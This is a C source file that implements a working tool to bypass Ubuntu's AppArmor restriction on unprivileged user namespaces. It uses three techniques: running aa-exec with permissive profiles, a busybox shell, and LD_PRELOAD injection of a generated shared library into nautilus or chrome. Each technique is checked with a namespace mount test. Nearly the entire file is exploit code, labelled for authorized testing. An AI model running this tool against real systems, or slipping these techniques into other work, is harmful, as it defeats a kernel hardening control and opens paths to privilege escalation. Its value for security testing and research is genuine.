// SPDX-License-Identifier: GPL-2.0-only
/*
 * userns_bypass.c
 *
 * Demonstrates three bypasses of Ubuntu's unprivileged user-namespace
 * restrictions (kernel.apparmor_restrict_unprivileged_userns) as described
 * in the Qualys Security Advisory (March 2025):
 *
 *   1. aa-exec   - transition to an AppArmor profile that allows userns
 *   2. busybox   - busybox's profile allows userns
 *   3. LD_PRELOAD- inject a constructor into nautilus (or similar) that
 *                  execs a shell; the shell inherits the allowing profile
 *
 * Build: gcc -O2 -Wall -Wextra -o userns_bypass userns_bypass.c
 * Usage: ./userns_bypass [--aa-exec|--busybox|--ldpreload|--all]
 *
 * WARNING: for authorized testing only.
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/wait.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <limits.h>
#include <getopt.h>

#define MOUNT_TEST_DIR "/tmp/.userns_bypass_mnt"
#define SHELL_SO       "/tmp/.userns_bypass_shell.so"
#define SHELL_C        "/tmp/.userns_bypass_shell.c"

/* ---------- helpers ---------- */

static int run_cmd(char *const argv[], char *const envp[])
{
    pid_t pid = fork();
    if (pid < 0) return -1;
    if (pid == 0) {
        if (envp) execve(argv[0], argv, envp);
        else      execvp(argv[0], argv);
        _exit(127);
    }
    int status;
    if (waitpid(pid, &status, 0) < 0) return -1;
    return WIFEXITED(status) ? WEXITSTATUS(status) : 1;
}

/*
 * The "mount test": try to create a user+mount namespace and perform a
 * tmpfs mount.  This succeeds iff the process has full capabilities in the
 * new namespace (i.e. the AppArmor userns restriction has been bypassed).
 */
static int run_mount_test(void)
{
    uid_t uid = getuid();
    gid_t gid = getgid();

    if (unshare(CLONE_NEWUSER | CLONE_NEWNS) < 0) {
        fprintf(stderr, "      unshare: %s\n", strerror(errno));
        return 1;
    }

    int fd = open("/proc/self/setgroups", O_WRONLY);
    if (fd >= 0) { if (write(fd, "deny", 4) < 0) {} close(fd); }

    fd = open("/proc/self/uid_map", O_WRONLY);
    if (fd < 0) { fprintf(stderr, "      uid_map open: %s\n", strerror(errno)); return 1; }
    if (dprintf(fd, "0 %d 1\n", uid) < 0) {
        fprintf(stderr, "      uid_map write: %s\n", strerror(errno));
        close(fd); return 1;
    }
    close(fd);

    fd = open("/proc/self/gid_map", O_WRONLY);
    if (fd < 0) { fprintf(stderr, "      gid_map open: %s\n", strerror(errno)); return 1; }
    if (dprintf(fd, "0 %d 1\n", gid) < 0) {
        fprintf(stderr, "      gid_map write: %s\n", strerror(errno));
        close(fd); return 1;
    }
    close(fd);

    mkdir(MOUNT_TEST_DIR, 0755);
    if (mount("none", MOUNT_TEST_DIR, "tmpfs", 0, NULL) < 0) {
        fprintf(stderr, "      mount: %s\n", strerror(errno));
        rmdir(MOUNT_TEST_DIR);
        return 1;
    }

    umount(MOUNT_TEST_DIR);
    rmdir(MOUNT_TEST_DIR);
    return 0;
}

/* Return 1 if /etc/apparmor.d/<profile> exists and contains a userns rule */
static int profile_allows_userns(const char *profile)
{
    char path[256];
    snprintf(path, sizeof(path), "/etc/apparmor.d/%s", profile);

    FILE *f = fopen(path, "r");
    if (!f) return 0;

    char line[512];
    int has = 0;
    while (fgets(line, sizeof(line), f)) {
        char *hash = strchr(line, '#');
        if (hash) *hash = '\0';

        char *p = line;
        while ((p = strstr(p, "userns")) != NULL) {
            if ((p == line || p[-1] == ' ' || p[-1] == '\t') &&
                (p[6] == '\0' || p[6] == ' ' || p[6] == '\t' ||
                 p[6] == ',' || p[6] == '\n')) {
                has = 1;
                break;
            }
            p += 6;
        }
        if (has) break;
    }
    fclose(f);
    return has;
}

/* ---------- system status ---------- */

static void report_status(void)
{
    printf("========================================\n");
    printf(" Ubuntu Userns Restriction Bypass Tool\n");
    printf("========================================\n\n");

    const char *sysctls[] = {
        "/proc/sys/kernel/apparmor_restrict_unprivileged_userns",
        "/proc/sys/kernel/apparmor_restrict_unprivileged_unconfined",
        NULL
    };
    for (int i = 0; sysctls[i]; i++) {
        FILE *f = fopen(sysctls[i], "r");
        if (!f) { printf("[i] %s: not present\n", sysctls[i]); continue; }
        char buf[32] = {0};
        if (fgets(buf, sizeof(buf), f))
            printf("[i] %s = %s", sysctls[i], buf);
        fclose(f);
    }

    if (geteuid() == 0) {
        printf("\n[!] Running as root: userns restrictions apply only to\n"
               "    unprivileged users.  Results are not meaningful.\n");
    }
    printf("\n");
}

/* ---------- baseline ---------- */

static int test_baseline(const char *self)
{
    printf("[*] Baseline: direct userns creation\n");
    char *argv[] = { (char *)self, "--mount-test", NULL };
    if (run_cmd(argv, NULL) == 0) {
        printf("[+] Direct userns with full caps WORKS\n"
               "    (system not restricted, or restriction disabled)\n");
        return 0;
    }
    printf("[-] Direct userns BLOCKED (restriction is active)\n");
    return 1;
}

/* ---------- bypass 1: aa-exec ---------- */

static int bypass_aa_exec(const char *self)
{
    printf("[*] Bypass 1: aa-exec\n");
    if (access("/usr/bin/aa-exec", X_OK) != 0) {
        printf("[!] aa-exec not found - skipping\n");
        return -1;
    }

    const char *profiles[] = {
        "trinity", "chrome", "chromium", "flatpak",
        "firefox", "nautilus", "totem", "unconfined", NULL
    };

    for (int i = 0; profiles[i]; i++) {
        printf("    trying profile '%s'\n", profiles[i]);
        char *argv[] = {
            "/usr/bin/aa-exec", "-p", (char *)profiles[i],
            "--", (char *)self, "--mount-test", NULL
        };
        if (run_cmd(argv, NULL) == 0) {
            printf("[+] aa-exec bypass WORKS with profile '%s'\n", profiles[i]);
            return 0;
        }
    }
    printf("[-] aa-exec bypass FAILED\n");
    return 1;
}

/* ---------- bypass 2: busybox ---------- */

static int bypass_busybox(const char *self)
{
    printf("[*] Bypass 2: busybox\n");

    const char *bb = NULL;
    if (access("/usr/bin/busybox", X_OK) == 0)      bb = "/usr/bin/busybox";
    else if (access("/bin/busybox", X_OK) == 0)     bb = "/bin/busybox";

    if (!bb) {
        printf("[!] busybox not found - skipping\n");
        return -1;
    }
    if (!profile_allows_userns("busybox")) {
        printf("[!] busybox profile does not contain a userns rule - skipping\n");
        return 1;
    }

    char cmd[PATH_MAX + 64];
    snprintf(cmd, sizeof(cmd), "'%s' --mount-test", self);
    char *argv[] = { (char *)bb, "sh", "-c", cmd, NULL };

    if (run_cmd(argv, NULL) == 0) {
        printf("[+] busybox bypass WORKS\n");
        return 0;
    }
    printf("[-] busybox bypass FAILED\n");
    return 1;
}

/* ---------- bypass 3: LD_PRELOAD ---------- */

static int compile_shell_so(void)
{
    FILE *f = fopen(SHELL_C, "w");
    if (!f) return -1;

    fprintf(f,
        "#define _GNU_SOURCE\n"
        "#include <unistd.h>\n"
        "#include <stdlib.h>\n"
        "static char * const empty_env[] = { NULL };\n"
        "static void __attribute__((constructor)) do_exec(void) {\n"
        "    const char *self = getenv(\"BYPASS_SELF\");\n"
        "    if (!self) _exit(1);\n"
        "    char *argv[] = { (char *)self, \"--mount-test\", NULL };\n"
        "    execve(self, argv, empty_env);\n"
        "    _exit(2);\n"
        "}\n");
    fclose(f);

    char cmd[512];
    snprintf(cmd, sizeof(cmd),
        "gcc -fpic -shared -o %s %s 2>/dev/null", SHELL_SO, SHELL_C);
    int r = system(cmd);
    unlink(SHELL_C);
    if (r != 0) { unlink(SHELL_SO); return -1; }
    return 0;
}

static int bypass_ldpreload(const char *self)
{
    printf("[*] Bypass 3: LD_PRELOAD\n");

    if (compile_shell_so() != 0) {
        printf("[!] failed to compile shell.so (is gcc available?) - skipping\n");
        return -1;
    }

    const char *candidates[] = {
        "/usr/bin/nautilus",
        "/usr/bin/google-chrome",
        "/usr/bin/chromium",
        "/usr/bin/flatpak",
        NULL
    };

    int result = 1;
    for (int i = 0; candidates[i]; i++) {
        if (access(candidates[i], X_OK) != 0) continue;

        const char *base = strrchr(candidates[i], '/');
        base = base ? base + 1 : candidates[i];
        if (!profile_allows_userns(base)) continue;

        printf("    trying LD_PRELOAD into %s\n", candidates[i]);

        char preload[512], self_env[PATH_MAX + 16];
        snprintf(preload, sizeof(preload), "LD_PRELOAD=%s", SHELL_SO);
        snprintf(self_env, sizeof(self_env), "BYPASS_SELF=%s", self);

        char *envp[] = { preload, self_env, NULL };
        char *argv[] = { (char *)candidates[i], NULL };

        if (run_cmd(argv, envp) == 0) {
            printf("[+] LD_PRELOAD bypass WORKS via %s\n", candidates[i]);
            result = 0;
            break;
        }
    }

    unlink(SHELL_SO);
    if (result == 0) return 0;
    printf("[-] LD_PRELOAD bypass FAILED\n");
    return 1;
}

/* ---------- main ---------- */

static void usage(const char *prog)
{
    printf("Usage: %s [OPTIONS]\n", prog);
    printf("  --aa-exec       test only aa-exec bypass\n");
    printf("  --busybox       test only busybox bypass\n");
    printf("  --ldpreload     test only LD_PRELOAD bypass\n");
    printf("  --all           test all (default)\n");
    printf("  --no-baseline   skip baseline test\n");
    printf("  --help          show this help\n\n");
    printf("Demonstrates bypasses of Ubuntu's unprivileged userns restriction.\n");
    printf("For authorized testing only.\n");
}

int main(int argc, char **argv)
{
    /* Internal mode: this binary is re-invoked via --mount-test from the
       bypassed context; do the userns mount test and exit. */
    for (int i = 1; i < argc; i++)
        if (strcmp(argv[i], "--mount-test") == 0)
            return run_mount_test();

    int do_aa = 0, do_bb = 0, do_ld = 0, do_baseline = 1, opt_all = 0;

    static struct option lo[] = {
        {"aa-exec",     no_argument, 0, 'a'},
        {"busybox",     no_argument, 0, 'b'},
        {"ldpreload",   no_argument, 0, 'l'},
        {"all",         no_argument, 0, 'A'},
        {"no-baseline", no_argument, 0, 'n'},
        {"help",        no_argument, 0, 'h'},
        {0,0,0,0}
    };

    int c;
    while ((c = getopt_long(argc, argv, "ablAnh", lo, NULL)) != -1) {
        switch (c) {
        case 'a': do_aa = 1; break;
        case 'b': do_bb = 1; break;
        case 'l': do_ld = 1; break;
        case 'A': opt_all = 1; break;
        case 'n': do_baseline = 0; break;
        case 'h': usage(argv[0]); return 0;
        default:  usage(argv[0]); return 1;
        }
    }

    if (opt_all || (!do_aa && !do_bb && !do_ld))
        do_aa = do_bb = do_ld = 1;

    /* Resolve our own path - children/exec chains need it */
    char self[PATH_MAX];
    ssize_t n = readlink("/proc/self/exe", self, sizeof(self) - 1);
    if (n < 0) { perror("readlink"); return 1; }
    self[n] = '\0';

    report_status();

    int baseline = -1;
    if (do_baseline) { baseline = test_baseline(self); printf("\n"); }

    int r1 = -1, r2 = -1, r3 = -1;
    if (do_aa) { r1 = bypass_aa_exec(self); printf("\n"); }
    if (do_bb) { r2 = bypass_busybox(self); printf("\n"); }
    if (do_ld) { r3 = bypass_ldpreload(self); printf("\n"); }

    printf("========================================\n");
    printf(" Summary\n");
    printf("========================================\n");
    if (do_baseline)
        printf("  Baseline userns:   %s\n",
               baseline == 0 ? "WORKS (not restricted)" : "BLOCKED");
    if (do_aa) printf("  aa-exec bypass:    %s\n",
               r1 == 0 ? "WORKS" : r1 < 0 ? "N/A" : "FAILED");
    if (do_bb) printf("  busybox bypass:    %s\n",
               r2 == 0 ? "WORKS" : r2 < 0 ? "N/A" : "FAILED");
    if (do_ld) printf("  LD_PRELOAD bypass: %s\n",
               r3 == 0 ? "WORKS" : r3 < 0 ? "N/A" : "FAILED");
    printf("========================================\n");

    return 0;
}
